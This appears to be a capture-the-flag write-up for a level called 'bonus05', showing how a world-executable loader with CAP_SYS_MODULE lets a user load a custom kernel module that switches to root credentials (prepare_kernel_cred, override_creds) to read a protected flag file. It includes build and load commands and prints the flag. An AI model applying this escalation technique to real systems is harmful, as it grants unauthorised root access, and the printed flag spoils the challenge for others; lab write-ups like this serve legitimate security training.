# bonus05

Flag: `7oa2eihe3ohohzee5gob2aing`

**Step 1.** Look at the loader and its source:

```bash
ls -la /opt/snowcrash/bonus05/
cat /opt/snowcrash/bonus05/rife_loader.c
```

**What we find.** `rife` is world executable and carries
`CAP_SYS_MODULE`. It calls `finit_module(2)` on the `.ko` you hand it,
so any kernel module we can build gets loaded into the running kernel.
The source comment says the flag is exposed at `/proc/rife` once the
module is loaded.

**Step 2.** Check that kernel headers and toolchain are on the box:

```bash
uname -r
ls -la /lib/modules/$(uname -r)/build
which gcc make
```

**Step 3.** Write a minimal kernel module that reads
`/home/flagbonus05/.flag` from kernelspace and exposes it at
`/proc/rife2`. `filp_open` runs VFS permission checks against the
current credentials, so switch to root creds inside the module first
using `prepare_kernel_cred(&init_task)` and `override_creds`. See
`resources/rife.c` and `resources/Makefile`.

**Step 4.** Build, load through the capability holder, read:

```bash
cd ~/rife_build && cp resources/rife.c resources/Makefile .
make -C /lib/modules/$(uname -r)/build M=$(pwd) modules
/opt/snowcrash/bonus05/rife $(pwd)/rife.ko
cat /proc/rife2
# 7oa2eihe3ohohzee5gob2aing
```
